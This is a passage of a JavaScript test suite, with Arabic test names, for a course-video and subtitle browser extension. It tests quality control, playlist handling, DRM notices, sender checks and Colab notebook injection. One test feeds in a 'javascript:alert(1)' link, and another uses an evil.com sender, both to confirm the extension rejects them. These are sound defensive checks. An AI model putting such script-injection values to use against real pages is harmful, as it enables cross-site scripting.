  store.addNet(tid, [{ kind: 'fetch', url: 'https://course.example/__textTrack/ar.1.vtt', ct: 'text/vtt', status: 200, body: 'WEBVTT\n\n00:00:01.000 --> 00:00:02.000\nسطر ١\n\n00:00:03.000 --> 00:00:04.000\nسطر ٢\n' }]);
  const ttId = store.getCandidates(tid).find((c) => c.url.includes('__textTrack')).id;
  ok(store.getBody(tid, ttId).includes('سطر ٢'), 'يحدّث جسم __textTrack عند زيادة المؤقتات');

  const unchanged = store.setDom(tid, { url: 'https://course.example/lesson?key=secret123', isTop: true, videos: [], iframes: ['https://accounts.google.com/login'] });
  const unchanged2 = store.setDom(tid, { url: 'https://course.example/lesson?key=secret123', isTop: true, videos: [], iframes: ['https://accounts.google.com/login'] });
  eq(unchanged, true);
  eq(unchanged2, false, 'تكرار نفس لقطة DOM يرجع false');

  const diag = store.exportAll().tabs.find((t) => t.tabId === tid);
  ok(diag && !diag.context.url.includes('secret123'), 'يزيل معلمات الاستعلام من تشخيص الروابط');

  store.setContext(200, { url: 'https://course.example/login?token=abc', isTop: true });
  ok(!store.exportAll().tabs.some((t) => t.tabId === 200), 'يستبعد التبويبات الحساسة كليًا من التشخيص');
  store.pruneTab(tid);
  store.pruneTab(200);
});

await test('player_main & panel_ports: proxy capture on existing globals, reset quality, extOnly enforcement', async () => {
  const vm = await import('node:vm');
  let capInst = null;
  const states = [];
  const dashPlayer = { _id: 'dash1', getRepresentationsByType: () => [{ id: '1', height: 720, bandwidth: 1e6 }], getCurrentRepresentationForType: () => ({ id: '1', height: 720 }), getSettings: () => ({ streaming: { abr: { autoSwitchBitrate: { video: false } } } }), setRepresentationForTypeById() {}, setAutoSwitchQualityFor() {} };
  const pWin = {
    document: { hidden: false, querySelectorAll: () => [], getElementById: () => null, addEventListener() {} },
    Plyr: function ExistingPlyr() { this.quality = 720; },
    dashjs: { MediaPlayer: () => ({ create: () => dashPlayer }) },
    localStorage: { getItem: () => null, setItem() {}, removeItem() {} },
    CustomEvent: class { constructor(t, o) { this.type = t; this.detail = o.detail; } },
    dispatchEvent: (e) => { if (e.type === 'subex-pc-state') states.push(JSON.parse(e.detail)); },
    listeners: {},
    addEventListener: (ev, fn) => { pWin.listeners[ev] = fn; },
    setTimeout, clearTimeout,
    setInterval: (...a) => { const t = setInterval(...a); if (t && t.unref) t.unref(); return t; },
    clearInterval,
  };
  pWin.document.querySelectorAll = (sel) => (sel === 'video' ? [{ videoWidth: 1280, videoHeight: 720, currentSrc: 'x', querySelectorAll: () => [] }] : []);
  pWin.window = pWin;
  vm.createContext(pWin);
  vm.runInContext(readFileSync(path.join(ROOT, 'content/player_main.js'), 'utf8'), pWin);
  capInst = new pWin.Plyr();
  ok(capInst && capInst.quality === 720, 'يغلف Plyr حتى لو سبق تحميله');
  const dp = pWin.dashjs.MediaPlayer().create();
  ok(dp === dashPlayer, 'يلتقط المشغّل الفعلي من .create()');
  pWin.listeners['subex-pc-cmd']({ detail: JSON.stringify({ cmd: 'quality', q: null }) });

  const pp = await import(path.join(ROOT, 'background/panel_ports.js'));
  const prevChrome = globalThis.chrome;
  globalThis.chrome = { runtime: { id: 'myextid', getURL: (s = '') => 'chrome-extension://myextid/' + s } };
  try {
    eq(pp.isExtSender({ id: 'myextid', url: 'chrome-extension://myextid/ui/panel/panel.html' }), true);
    eq(pp.isExtSender({ id: 'myextid', url: 'https://evil.com/page.html' }), false, 'يرفض صفحات الويب كمرسل امتداد');
    eq(pp.isExtSender({ id: 'otherid', url: 'chrome-extension://otherid/x.html' }), false);
  } finally {
    globalThis.chrome = prevChrome;
  }
});

test('CourseStudio v2.2.0: الهوية الجديدة، PC_ACTION، العلامات الزمنية، وحماية السياق عند إعادة التحميل', async () => {
  const cons = await import(path.join(ROOT, 'core/constants.js'));
  const mf = JSON.parse(readFileSync(path.join(ROOT, 'manifest.json'), 'utf8'));
  ok(mf.short_name === 'CourseStudio' && mf.name.includes('ستوديو الكورسات'), 'اسم الإضافة يعكس التحكم بالفيديو والترجمات');
  eq(cons.MSG.PC_ACTION, 'pc-action');
  eq(cons.STORE.BOOKMARKS, 'videoBookmarks');
  const pcSrc = readFileSync(path.join(ROOT, 'content/player_controls.js'), 'utf8');
  const cmSrc = readFileSync(path.join(ROOT, 'content/content_main.js'), 'utf8');
  ok(pcSrc.includes('isExtAlive') && pcSrc.includes("msg.type === 'pc-action'") && pcSrc.includes('ab-b'), 'player_controls محمي بعد إعادة التحميل ويدعم A-B loop');
  ok(cmSrc.includes('isExtAlive'), 'content_main محمي بعد إعادة التحميل');
});

test('runHlsSubs: لا يجلب مقاطع الفيديو (.ts/.m4s/.mp4) باعتبارها ملفات ترجمة', async () => {
  let segFetches = 0;
  const origFetch = globalThis.fetch;
  globalThis.fetch = async (u) => {
    const s = String(u);
    if (/\.(ts|m4s|mp4)/i.test(s)) segFetches++;
    return { ok: true, status: 200, url: s, headers: new Headers(), text: async () => '' };
  };
  try {
    store.setContext(303, { url: 'https://ibnalazhar.com/lesson/1', title: 'درس تجريبي', isTop: true });
    store.addNet(303, [{
      kind: 'fetch',
      url: 'https://vz-cdn.b-cdn.net/abc/720p/video.m3u8',
      status: 200,
      ct: 'application/vnd.apple.mpegurl',
      body: '#EXTM3U\n#EXT-X-TARGETDURATION:4\n#EXTINF:4.0,\nseg0.ts\n#EXTINF:4.0,\nseg1.ts\n#EXTINF:4.0,\nseg2.m4s\n#EXT-X-ENDLIST\n',
    }]);
    const job = await jobsMod.runExtraction(303);
    eq(segFetches, 0, 'يجب ألا يجلب أي مقطع فيديو .ts/.m4s');
    eq(job.status, 'needs-input', 'ينتهي فورًا إلى needs-input بدل التعليق');
    store.pruneTab(303);
  } finally {
    globalThis.fetch = origFetch;
  }
});

test('runHlsSubs: يفحص أول مقطع بلا امتداد فقط ويخرج فورًا إذا لم يكن ترجمة', async () => {
  let hits = 0;
  const origFetch = globalThis.fetch;
  globalThis.fetch = async (u) => {
    hits++;
    return {
      ok: true,
      status: 200,
      url: String(u),
      headers: new Headers({ 'content-type': 'video/mp2t' }),
      text: async () => 'BINARY_DATA',
    };
  };
  try {
    store.setContext(304, { url: 'https://ibnalazhar.com/lesson/2', title: 'درس 2', isTop: true });
    store.addNet(304, [{
      kind: 'fetch',
      url: 'https://cdn.example/noext/video.m3u8',
      status: 200,
      ct: 'application/vnd.apple.mpegurl',
      body: '#EXTM3U\n#EXT-X-TARGETDURATION:4\n' + Array.from({ length: 120 }, (_, i) => `#EXTINF:4.0,\nchunk_${i}`).join('\n') + '\n#EXT-X-ENDLIST\n',
    }]);
    const job = await jobsMod.runExtraction(304);
    eq(hits, 1, 'يكتفي بفحص chunk_0 فقط ويوقف الـ 119 الباقية');
    eq(job.status, 'needs-input');
    store.pruneTab(304);
  } finally {
    globalThis.fetch = origFetch;
  }
});

test('ibnCollectLessonsInPage: ينتظر hydration ويفتح الأقسام المطوية العامة', async () => {
  const fnSrc = ibn.ibnCollectLessonsInPage.toString();
  ok(fnSrc.includes('aria-expanded="false"') && fnSrc.includes("inShell") && fnSrc.includes('document.querySelector'), 'دعم hydration وتوسيع الأقسام خارج الشريط العلوي');
});

test('course_harvest + universal_batch: حصّاد عام بلا كلمات جامدة، توسيع <details>/accordions، وإلغاء الدفعة العامة', async () => {
  const harvest = await import(path.join(ROOT, 'core/course_harvest.js'));
  const uni = await import(path.join(ROOT, 'background/universal_batch.js'));
  eq(harvest.isYouTubePlaylistUrl('https://www.youtube.com/playlist?list=PL123'), true);
  eq(harvest.isYouTubePlaylistUrl('https://lotfyzahran.example/course/1'), false);
  eq(uni.cancelUniversalBatch(), false);

  // محاكاة صفحة كورس عامة فيها <details> مطوي وأقسام بأي مسميات مختلفة عن كلمات الشرح الجامدة
  const det = { open: false, dataset: {}, closest: () => null };
  const hiddenBtn = {
    disabled: false, dataset: {}, innerText: 'الفصل الخامس: الكيمياء الحيوية',
    getAttribute: (k) => (k === 'aria-expanded' ? 'false' : null),
    closest: () => null,
    clicked: false,
    click() { this.clicked = true; this.setExp = 'true'; linksAfterExpand.push({ href: 'https://lotfyzahran.example/unit/5/lec/12', innerText: 'الدرس 12 مشاهدة', closest: () => null, getAttribute: () => null }); },
  };
  const linksAfterExpand = [
    { href: 'https://lotfyzahran.example/home', innerText: 'الرئيسية', closest: () => ({}), getAttribute: () => null },
    { href: 'https://lotfyzahran.example/unit/5/lec/10', innerText: 'الدرس 10 مشاهدة', closest: () => null, getAttribute: () => null },
    { href: 'https://lotfyzahran.example/unit/5/lec/11', innerText: 'واجب الدرس 11 عرض', closest: () => null, getAttribute: () => null },
  ];
  const prevDoc = globalThis.document;
  const prevLoc = globalThis.location;
  globalThis.location = { href: 'https://lotfyzahran.example/course/5', origin: 'https://lotfyzahran.example', pathname: '/course/5' };
  globalThis.document = {
    title: 'كورس لطفي زهران',
    querySelector: (sel) => (sel.includes('a[href]') ? linksAfterExpand[1] : { innerText: 'كورس ثالثة ثانوي' }),
    querySelectorAll: (sel) => {
      if (sel.startsWith('details')) return det.open ? [] : [det];
      if (sel.includes('aria-expanded="false"')) return hiddenBtn.clicked ? [] : [hiddenBtn];
      if (sel === 'a[href]') return linksAfterExpand;
      return [];
    },
  };
  try {
    const res = await harvest.expandAndCollectCourseInPage();
    ok(det.open === true, 'يفتح <details> المغلق');
    ok(hiddenBtn.clicked === true, 'يوسّع أقسام aria-expanded حتى بلا كلمة الشرح/المذاكرة');
    ok(res.lessons.some((l) => l.url.includes('/unit/5/lec/12')) && res.lessons.length === 3, 'يلتقط الدروس بعد التوسيع ويستبعد الروابط العامة');
  } finally {
    globalThis.document = prevDoc;
    globalThis.location = prevLoc;
  }
});

test('CourseStudio v2.3.8: عدم كتم الصوت عند 100%، ترقية controls=0 بـ DNR، قائمة YouTube الحديثة، ونزول نموذج CPU في Colab', () => {
  const pcSrc = readFileSync(path.join(ROOT, 'content/player_controls.js'), 'utf8');
  const pcvSrc = readFileSync(path.join(ROOT, 'ui/panel/player_controls_view.js'), 'utf8');
  const pmSrc = readFileSync(path.join(ROOT, 'content/player_main.js'), 'utf8');
  const reSrc = readFileSync(path.join(ROOT, 'background/rules_engine.js'), 'utf8');
  const nbRaw = readFileSync(path.join(ROOT, 'colab/Whisper_T4_Subtitles.ipynb'), 'utf8');
  ok(!pcSrc.includes('.suspend()'), 'applyBoost لا يوقف AudioContext مطلقًا بعد الارتباط');
  ok(pcSrc.includes('yt-player-quality') && pcSrc.includes('previousQuality') && pcSrc.includes('lastDispatchedQ'), 'يزرع yt-player-quality بالصيغة الحديثة ولا يعيد فرض الجودة على طفرات DOM');
  ok(pcvSrc.includes('100% (عادي)') && !pcvSrc.includes("[1, 'إيقاف']"), 'زر التضخيم الافتراضي يعرض 100% (عادي)');
  ok(pmSrc.includes('onPlaybackQualityChange') && !pmSrc.includes('p.seekTo(') && !pmSrc.includes('=== 3'), 'YouTube لا يكرر setPlaybackQualityRange أو seekTo داخل BUFFERING لتفادي توقف الفيديو');
  ok(pmSrc.includes('player-settings-icon') && pmSrc.includes('yt-list-item-view-model') && pmSrc.includes('subex_c0'), 'يدعم قائمة إعدادات YouTube الحديثة 2026 مع إخفاء بصري للأدوات الزائدة عند subex_c0');
  ok(reSrc.includes('subex_c0') && reSrc.includes('addOrReplaceParams'), 'يضيف قاعدة DNR لترقية controls=0 إلى controls=1&subex_c0=1 داخل إطارات YouTube');
  ok(nbRaw.includes("if DEVICE == 'cpu':") && nbRaw.includes("'small'"), 'نوتبوك Colab ينزّل النموذج تلقائيًا عند العمل على CPU بدون GPU');
});

test('YouTube: استعادة الجودة بعد انحدار خارجي مع قائمة جاهزة غير قابلة للاستخدام (سلوك في node:vm)', async () => {
  const vm = await import('node:vm');
  const calls = [];
  const timeouts = [];
  const intervals = [];
  let quality = 'tiny';
  let qualityListener = null;
  let cmdListener = null;
  const video = {
    videoWidth: 640,
    videoHeight: 144,
    currentSrc: 'https://www.youtube.com/embed/x',
    addEventListener() {},
    querySelectorAll: () => [],
  };
  const player = {
    getAvailableQualityLevels: () => ['hd1080', 'hd720', 'medium', 'tiny', 'auto'],
    getPlaybackQuality: () => quality,
    setPlaybackQualityRange: (...a) => calls.push(['range', ...a]),
    setPlaybackQuality: (...a) => calls.push(['set', ...a]),
    addEventListener: (ev, fn) => { if (ev === 'onPlaybackQualityChange') qualityListener = fn; },
    querySelector: () => null,
  };
  const settingsBtn = { click() {} };
  const doc = {
    hidden: false,
    documentElement: { classList: { add() {}, remove() {} } },
    getElementById: (id) => (id === 'movie_player' ? player : null),
    querySelector: (sel) => (/player-settings-icon|Playback Settings/i.test(sel) ? settingsBtn : null),
    querySelectorAll: (sel) => (sel === 'video' ? [video] : []),
    addEventListener() {},
  };
  const win = {
    document: doc,
    location: { hostname: 'example.com', search: '' },
    localStorage: { getItem: () => null, setItem() {}, removeItem() {} },
    CustomEvent: class { constructor(t, o) { this.type = t; this.detail = o.detail; } },
    dispatchEvent() {},
    addEventListener: (ev, fn) => { if (ev === 'subex-pc-cmd') cmdListener = fn; },
    setTimeout: (fn, ms) => {
      const t = setTimeout(() => { const i = timeouts.indexOf(t); if (i >= 0) timeouts.splice(i, 1); fn(); }, ms);
      timeouts.push(t);
      return t;
    },
    clearTimeout: (t) => {
      clearTimeout(t);
      const i = timeouts.indexOf(t);
      if (i >= 0) timeouts.splice(i, 1);
    },
    setInterval: (fn, ms) => {
      const t = setInterval(fn, ms);
      if (t.unref) t.unref();
      intervals.push(t);
      return t;
    },
    clearInterval: (t) => {
      clearInterval(t);
      const i = intervals.indexOf(t);
      if (i >= 0) intervals.splice(i, 1);
    },
  };
  win.window = win;
  vm.createContext(win);
  vm.runInContext(readFileSync(path.join(ROOT, 'content/player_main.js'), 'utf8'), win);
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
  try {
    cmdListener({ detail: JSON.stringify({ cmd: 'quality', q: 360 }) });
    await sleep(900);
    ok(typeof qualityListener === 'function', 'يشغّل على تغيير جودة المشغّل');
    cmdListener({ detail: JSON.stringify({ cmd: 'quality', q: 360 }) });
    await sleep(100);
    ok(calls.some((c) => c[0] === 'set' && c[1] === 'medium'), 'القائمة الجاهزة لكن غير القابلة للاستخدام تُسقط إلى API');
    const before = calls.length;
    quality = 'tiny';
    video.videoHeight = 144;
    qualityListener();
    await sleep(900);
    ok(calls.slice(before).some((c) => c[0] === 'set' && c[1] === 'medium'), 'يعيد تثبيت medium بعد انحدار خارجي بلا cmd جديد');
  } finally {
    for (const t of timeouts) clearTimeout(t);
    for (const t of intervals) clearInterval(t);
  }
});

test('pcBest: إطار الدرس بالجودات يتفوّق على الإطار العلوي الأكبر (سلوك في node:vm)', async () => {
  const vm = await import('node:vm');
  const src = readFileSync(path.join(ROOT, 'ui/panel/player_controls_view.js'), 'utf8')
    .replace(/^import .*?;$/gm, '')
    .replace(/^export /gm, '');
  const ctx = vm.createContext({});
  vm.runInContext(`${src}\nglobalThis.__pc = pc; globalThis.__pcBest = pcBest;`, ctx);
  const withQuality = { hasVideo: true, width: 640, height: 360, quality: { available: [1080, 720, 360, 144] } };
  ctx.__pc.frames = { '0': { hasVideo: true, width: 1920, height: 1080 }, '7': { ...withQuality, tag: 'lesson' } };
  ok(ctx.__pcBest().tag === 'lesson', 'إطار الجودات يُختار قبل المساحة الأكبر');
  ctx.__pc.frames = { '0': { ...withQuality, tag: 'top' }, '7': { ...withQuality, tag: 'lesson' } };
  ok(ctx.__pcBest().tag === 'lesson', 'الإطار غير العلوي يُختار عند تساوي الجودات');
  ctx.__pc.frames = { '3': { ...withQuality, tag: 'small', width: 0, height: 0 }, '4': { ...withQuality, tag: 'big', width: 1920, height: 1080 } };
  ok(ctx.__pcBest().tag === 'big', 'مكافأة المساحة غير الصفرية تفصل بين إطارين متساويين بالجودات');
  ctx.__pc.frames = { '7': { ...withQuality, tag: 'few', width: 640, height: 360, count: 1 }, '8': { ...withQuality, tag: 'many', width: 320, height: 180, count: 9 } };
  ok(ctx.__pcBest().tag === 'many', 'وزن count نفسه المستخدم في resolveVideoFrameId يفصل بين إطارين متساويين بالجودات');
});

test('apply: مصدر فيديو جديد يعيد تطبيق الجودة بعد نفاد المحاولات (سلوك في node:vm)', async () => {
  const vm = await import('node:vm');
  let currentSrc = 'https://example.com/lesson1/144p.mp4';
  const setCalls = [];
  const sources = [360, 720].map((h) => ({
    src: `https://example.com/lesson1/${h}p.mp4`,
    getAttribute: (k) => (k === 'size' ? String(h) : null),
  }));
  const video = {
    videoWidth: 1280,
    videoHeight: 144,
    paused: true,
    currentTime: 0,
    playbackRate: 1,
    get currentSrc() { return currentSrc; },
    get src() { return currentSrc; },
    set src(v) {
      setCalls.push(v);
      if (currentSrc.includes('lesson1')) throw new Error('المحوّل رفض إعادة التحميل');
    },
    querySelectorAll: (sel) => (sel === 'source' ? sources : []),
    addEventListener() {},
  };
  const intervals = [];
  const timeouts = [];
  let cmdListener = null;
  const doc = {
    hidden: false,
    documentElement: { classList: { add() {}, remove() {} } },
    getElementById: () => null,
    querySelector: () => null,
    querySelectorAll: (sel) => (sel === 'video' ? [video] : []),
    addEventListener() {},
  };
  const win = {
    document: doc,
    location: { hostname: 'example.com', search: '' },
    localStorage: { getItem: () => null, setItem() {}, removeItem() {} },
    CustomEvent: class { constructor(t, o) { this.type = t; this.detail = o.detail; } },
    dispatchEvent() {},
    addEventListener: (ev, fn) => { if (ev === 'subex-pc-cmd') cmdListener = fn; },
    setTimeout: (fn, ms) => { const t = setTimeout(fn, ms); timeouts.push(t); return t; },
    clearTimeout: (t) => clearTimeout(t),
    setInterval: (fn, ms) => { const t = setInterval(fn, ms); if (t.unref) t.unref(); intervals.push(t); return t; },
    clearInterval: (t) => clearInterval(t),
  };
  win.window = win;
  vm.createContext(win);
  const raw = readFileSync(path.join(ROOT, 'content/player_main.js'), 'utf8');
  vm.runInContext(raw.replace(/\}\)\(\);\s*$/, 'globalThis.__apply = apply; globalThis.__attempts = () => attempts; })();'), win);
  try {
    cmdListener({ detail: JSON.stringify({ cmd: 'quality', q: 360, force: true }) });
    ok(setCalls.length === 1, 'أول طلب يصل إلى المحوّل');
    const blocked = setCalls.length;
    for (let i = 0; i < 4; i++) win.__apply(false);
    ok(setCalls.length === blocked + 3, 'المحوّل يُحجب بعد نفاد المحاولات');
    ok(win.__attempts() > 3, 'العدّاد بلغ الحاجز');
    currentSrc = 'https://example.com/lesson2/144p.mp4';
    win.__apply(false);
    ok(setCalls.length === blocked + 4, 'مصدر جديد يعيد استدعاء set بلا force');
  } finally {
    for (const t of timeouts) clearTimeout(t);
    for (const t of intervals) clearInterval(t);
  }
});

test('hlsManifestLevels: حدث emptied يصفّر جودات manifest من فيديو سابق (سلوك في node:vm)', async () => {
  const vm = await import('node:vm');
  const listeners = {};
  const winListeners = {};
  const win = {
    document: { hidden: false, querySelectorAll: () => [], getElementById: () => null, addEventListener: (ev, fn) => { listeners[ev] = fn; } },
    localStorage: { getItem: () => null, setItem() {}, removeItem() {} },
    CustomEvent: class { constructor(t, o) { this.type = t; this.detail = o.detail; } },
    dispatchEvent() {},
    addEventListener: (ev, fn) => { winListeners[ev] = fn; },
    setTimeout: (fn) => { const t = setTimeout(fn, 1); if (t.unref) t.unref(); return t; },
    clearTimeout,
    setInterval: () => ({ unref() {} }),
    clearInterval,
  };
  win.window = win;
  vm.createContext(win);
  const raw = readFileSync(path.join(ROOT, 'content/player_main.js'), 'utf8')
    .replace(/\}\)\(\);\s*$/, 'globalThis.__hlsLevels = () => hlsManifestLevels; })();');
  vm.runInContext(raw, win);
  winListeners['subex-hls-manifest']({ detail: JSON.stringify({ body: '#EXT-X-STREAM-INF:BANDWIDTH=1000000,RESOLUTION=1280x720\n720p.m3u8\n#EXT-X-STREAM-INF:BANDWIDTH=500000,RESOLUTION=854x480\n480p.m3u8' }) });
  ok(win.__hlsLevels().length === 2, 'قائمة manifest تُقرأ من الفيديو');
  listeners.emptied();
  ok(win.__hlsLevels().length === 0, 'emptied يمنع نسب جودات فيديو سابق لفيديو جديد');
});

test('applyBoost: onstatechange يستأنف AudioContext المعلّق (سلوك في node:vm)', async () => {
  const vm = await import('node:vm');
  let resumeCalls = 0;
  const ctx = {
    state: 'suspended',
    destination: {},
    createMediaElementSource: () => ({ connect() {} }),
    createGain: () => ({ gain: { value: 1 }, connect() {} }),
    createDynamicsCompressor: () => ({ threshold: {}, knee: {}, ratio: { value: 1 }, attack: {}, release: {}, connect() {} }),
    resume() { resumeCalls++; this.state = 'running'; return Promise.resolve(); },
  };
  const win = {
    navigator: { userActivation: { hasBeenActive: true } },
    URL,
    location: { href: 'https://example.com/lesson', origin: 'https://example.com' },
    AudioContext: function FakeCtx() { return ctx; },
    document: { hidden: false, querySelectorAll: () => [], addEventListener() {} },
    localStorage: { getItem: () => null, setItem() {}, removeItem() {} },
    CustomEvent: class { constructor(t, o) { this.type = t; this.detail = o.detail; } },
    dispatchEvent() {},
    addEventListener() {},
    setTimeout: (fn) => { const t = setTimeout(fn, 1); if (t.unref) t.unref(); return t; },
    clearTimeout,
    setInterval: () => ({ unref() {} }),
    clearInterval,
    chrome: { runtime: { id: 'x', onMessage: { addListener() {} }, sendMessage() {} }, storage: { local: { get() {} }, onChanged: { addListener() {} }, session: { get() {}, onChanged: { addListener() {} } } } },
  };
  win.window = win;
  vm.createContext(win);
  const raw = readFileSync(path.join(ROOT, 'content/player_controls.js'), 'utf8')
    .replace(/\}\)\(\);\s*$/, 'globalThis.__applyBoost = applyBoost; })();');
  vm.runInContext(raw, win);
  const video = { currentSrc: 'https://example.com/lesson/v.mp4', mediaKeys: null, addEventListener() {} };
  win.__applyBoost(video, 2);
  ok(resumeCalls === 1 && typeof ctx.onstatechange === 'function', 'التضخيم يربط onstatechange ويستأنف عند الإنشاء');
  ctx.state = 'suspended';
  ctx.onstatechange();
  ok(resumeCalls === 2 && ctx.state === 'running', 'التعليق بعد العودة من تاب آخر يُستأنف تلقائيًا');
});

test('buildHandoff: درس VdoCipher بلا ترجمة يُبلّغ حظر DRM بدل وعد بتنزيل محمي', async () => {
  const ch = await import(path.join(ROOT, 'background/colab_handoff.js'));
  const prevChrome = globalThis.chrome;
  globalThis.chrome = {
    runtime: { getManifest: () => ({ version: '2.3.8' }) },
    storage: { local: { get: (keys, cb) => cb({}) } },
  };
  try {
    store.setContext(7781, { url: 'https://ahmed-elgohary.com/userprofile/courses/course/26/sections/88/video/18101', title: 'المحاضرة الخامسة' });
    store.addNet(7781, [{ kind: 'media', url: 'https://cdn03.vdocipher.com/media/JfXL8C1K7e2AM/5ac62470/track.mp4', ct: 'video/mp4', status: 200, source: 'net', ts: Date.now() }]);
    const handoff = await ch.buildHandoff(7781);
    eq(handoff.videoPlan.mode, 'blocked', 'خطة الفيديو محظورة صراحةً عند DRM');
    ok(/DRM|vdocipher/i.test(handoff.videoPlan.reason), 'السبب يذكر DRM/VdoCipher بدل ادعاء توفر ملف قابل للتنزيل');
    eq(handoff.drmBlocked, true);
    ok(handoff.jobJson.langHint === 'ar' || typeof handoff.jobJson.langHint === 'string', 'تُبنى معاملات Colab حتى للحالة المحظورة');
  } finally {
    globalThis.chrome = prevChrome;
    store.pruneTab(7781);
  }
});

test('vdo_notice: تنبيه صادق عند خطأ VdoCipher 2105 مع زر YouTube إن وُجد (سلوك في node:vm)', async () => {
  const vm = await import('node:vm');
  function makeDoc(withYt) {
    const byId = new Map();
    const root = { appendChild(el) { byId.set(el.id, el); } };
    return {
      body: root,
      documentElement: root,
      getElementById: (id) => byId.get(id) || null,
      querySelectorAll: () => (withYt ? [{ href: 'https://www.youtube.com/watch?v=abc' }, { href: 'https://www.goharysupport.com/student?data=abc' }] : []),
      createElement: () => ({ style: { cssText: '' }, children: [], setAttribute() {}, append(...els) { this.children.push(...els); }, appendChild(el) { this.children.push(el); }, remove() {}, get textContent() { return this._t || ''; }, set textContent(v) { this._t = v; } }),
    };
  }
  let tick = null;
  const win = {
    open() {},
    top: null,
    URL,
    location: { href: 'https://ahmed-elgohary.com/lesson' },
    addEventListener() {},
    performance: { getEntriesByType: () => [{ name: 'https://license.vdocipher.com/auth4', responseStatus: 403 }] },
    setInterval: (fn) => { tick = fn; return 1; },
    clearInterval: () => { tick = null; },
  };
  win.window = win;
  win.top = win;
  vm.createContext(win);
  vm.runInContext(readFileSync(path.join(ROOT, 'content/vdo_notice.js'), 'utf8'), win);
  const doc = makeDoc(false);
  ok(win.showSubexVdoNotice(doc, win) === true, 'يُنشئ التنبيه عند استلام إشعار الفشل');
  const box = doc.getElementById('subex-vdo2105-notice');
  ok(box && /2105/.test(box.children[0].textContent) && !/تم|نجاح/i.test(box.children[1].textContent), 'النص يذكر الخطأ ولا يدّعي تجاوز DRM');
  ok(win.showSubexVdoNotice(doc, win) === false, 'لا يكرر التنبيه في نفس التحميل');
  const doc2 = makeDoc(true);
  win.showSubexVdoNotice(doc2, win);
  const btns = doc2.getElementById('subex-vdo2105-notice').children[2].children;
  ok(btns.some((b) => /YouTube/.test(b.textContent)), 'يعرض زر النسخة البديلة إن وُجد رابط YouTube');
  ok(btns.some((b) => /غير محمية/.test(b.textContent)), 'يعرض زر طلب نسخة غير محمية من دعم المنصة');
  const doc3 = makeDoc(false);
  win.__SUBEX_VDO_WATCH__(doc3, win);
  ok(typeof tick === 'function', 'مراقب Resource Timing يُسجَّل في الإطار العلوي');
  tick();
  ok(!!doc3.getElementById('subex-vdo2105-notice'), 'استجابة 403 من license.vdocipher.com تُظهر التنبيه تلقائيًا');
  const evilDoc = makeDoc(false);
  evilDoc.querySelectorAll = () => [{ href: 'javascript:alert(1)//youtube.com/watch?v=x' }];
  win.showSubexVdoNotice(evilDoc, win);
  ok(!evilDoc.getElementById('subex-vdo2105-notice').children[2].children.some((b) => /YouTube/.test(b.textContent)), 'رابط javascript: لا يصير زر YouTube');
  const hiddenDoc = makeDoc(false);
  hiddenDoc.body.innerText = 'Error 2105 — Linux غير مدعوم';
  win.performance = { getEntriesByType: () => [{ name: 'https://license.vdocipher.com/auth4', responseStatus: 0 }] };
  win.__SUBEX_VDO_WATCH__(hiddenDoc, win);
  tick();
  ok(!!hiddenDoc.getElementById('subex-vdo2105-notice'), 'نص الخطأ داخل المشغّل يكشف العطل حتى لو أخفى المتصفح responseStatus');
  ok(readFileSync(path.join(ROOT, 'content/content_main.js'), 'utf8').includes("if (typeof window.__SUBEX_VDO_WATCH__ === 'function') window.__SUBEX_VDO_WATCH__();"), 'المراقبة تُطلق في كل الإطارات لا في الإطار العلوي فقط');
});

test('injectColabConfig: يحقن إعدادات الدرس داخل خلايا .ipynb بنحو بايثون سليم', async () => {
  const ch = await import(path.join(ROOT, 'background/colab_handoff.js'));
  const raw = readFileSync(path.join(ROOT, 'colab/Whisper_T4_Subtitles.ipynb'), 'utf8');
  ok(raw.includes('faster-whisper>=1.1.0') && raw.includes('--prefer-binary') && !raw.includes('faster-whisper==1.0.3'), 'النوتبوك يثبت حزمة binary جاهزة بدون خطأ بناء av');
  ok(raw.includes('decode_audio_pcm') && raw.includes('AUDIO_INPUT') && raw.includes('AUDIO_CHUNKS') && raw.includes('numpy<2.5') && raw.includes('get_speech_timestamps') && !raw.includes('ctranslate2==4.4.0'), 'يقسم الصوت لأجزاء خفيفة عبر ffmpeg، يثبت numpy<2.5، ويفحص التوافق دون فرض حزمة غير متوفرة لبايثون 3.13');
  const out = ch.injectColabConfig(raw, {
    url: 'https://vz-cdn.b-cdn.net/vid/playlist.m3u8',
    audioUrl: 'https://vz-cdn.b-cdn.net/vid/audio.m4a',
    referer: 'https://iframe.mediadelivery.net/',
    lang: 'ar',
    title: 'درس "المتطابقات" #1',
  });
  const nb = JSON.parse(out);
  const src3 = nb.cells.find((c) => c.cell_type === 'code' && c.source.join('').includes('INPUT =')).source.join('');
  ok(src3.includes('vz-cdn.b-cdn.net/vid/playlist.m3u8') && src3.includes('audio.m4a') && src3.includes('iframe.mediadelivery.net'), 'الرابط والصوت والمرجع محقونان في INPUT');
  ok(src3.includes("LANGUAGE = \"ar\""), 'اللغة محقونة بأمان');
});

/* ================================================================
 * النتيجة النهائية (تُطبع بعد جميع الاختبارات)
 * ================================================================ */
await Promise.all(pending);
console.log('\n================================');
if (failures.length) {
  console.log(`النتيجة: ${passed} ناجح / ${failures.length} فاشل`);
  process.exit(1);
} else {
  console.log(`النتيجة: ${passed}/${passed} — كل الاختبارات ناجحة`);
}
